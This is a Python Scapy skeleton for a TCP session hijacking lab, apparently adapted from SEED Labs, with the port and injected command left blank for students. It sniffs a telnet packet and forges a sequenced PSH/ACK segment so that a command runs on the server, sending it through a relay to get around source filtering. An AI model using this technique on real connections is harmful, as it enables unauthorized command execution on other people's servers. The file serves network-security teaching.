#!/usr/bin/env python3
"""
TCP Session Hijacking - Scapy skeleton (SEED Labs Task 4/5, adapted).
Unlike the RST attack, you inject data WITHOUT resetting the connection,
so the session stays alive and the injected command actually runs.
Fill in every @@@@ yourself.
"""
import socket
from scapy.all import IP, TCP, sniff, raw

TELNET_PORT = @@@@          # the telnet port you found with nmap

# No iface= is passed to sniff(): this machine has a single network
# interface, and hardcoding its name (e.g. "eth0") breaks as soon as the
# real interface is named something else (ens4, enp0s3, ...), which is
# exactly why captures were coming back empty. Scapy picks the right
# interface itself from the routing table. If you ever need the name
# directly, run `ip -brief link` and ignore `lo`.

# inject(): same reasoning as the RST attack skeleton. This sandbox's
# virtual network silently drops any packet whose source isn't this
# machine's own real address, so the final send has to happen on
# whichever host you're impersonating (found straight from the packet's
# own spoofed source field). A small relay already running there does
# that for you - you still build the entire injected packet yourself.
RELAY_PORT = 7879

def inject(pkt):
    relay_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    relay_sock.sendto(raw(pkt), (pkt[IP].src, RELAY_PORT))

print(f"Sniffing one in-flight packet on port {TELNET_PORT}...")
pkt = sniff(filter=f"tcp and port {TELNET_PORT}", count=1)[0]

ip = IP(src=pkt[IP].src, dst=pkt[IP].dst)   # same direction as the client
tcp = TCP(
    sport=pkt[TCP].sport,
    dport=pkt[TCP].dport,
    flags="PA",
    seq=pkt[TCP].seq + len(bytes(pkt[TCP].payload)),
    ack=pkt[TCP].ack,
)
data = "@@@@\r"   # the exact command you want the server to execute

inject(ip / tcp / data)
print("Injected. Confirm over SSH whether the command actually ran on the server.")
